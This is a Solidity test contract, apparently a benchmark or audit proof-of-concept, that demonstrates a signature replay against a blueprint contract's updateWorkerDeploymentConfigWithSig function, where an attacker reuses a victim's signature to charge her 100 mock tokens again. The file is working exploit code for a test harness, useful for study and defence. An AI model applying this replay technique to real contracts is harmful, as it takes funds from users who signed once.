// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_112_L10_r1 is ExhibitHarness {
    uint256 private constant ALICE_PK = 0xA11CE;
    address private alice;
    address private bob = address(0xB0B);
    bytes32 private proj;
    bytes32 private req;
    bytes private sig;
    string private constant CONFIG = "config_v1";
    string private constant SERVER = "app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        alice = vm.addr(ALICE_PK);
        _setup();
        _firstUpdate();

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));

        _replay();
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);

        proj = keccak256("proj");
        vm.prank(alice);
        req = blueprint.createAgentWithToken(
            proj, "proposal", address(0), "server", address(mockToken)
        );

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(proj, req);
    }

    function _sign() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(proj, CONFIG, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ALICE_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _firstUpdate() private {
        sig = _sign();
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), proj, req, CONFIG, sig
        );
    }

    function _replay() private {
        uint256 beforeBal = mockToken.balanceOf(alice);
        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), proj, req, CONFIG, sig
        );
        uint256 afterBal = mockToken.balanceOf(alice);
        assertEq(beforeBal - afterBal, 100e18, "replay did not charge victim");
    }
}
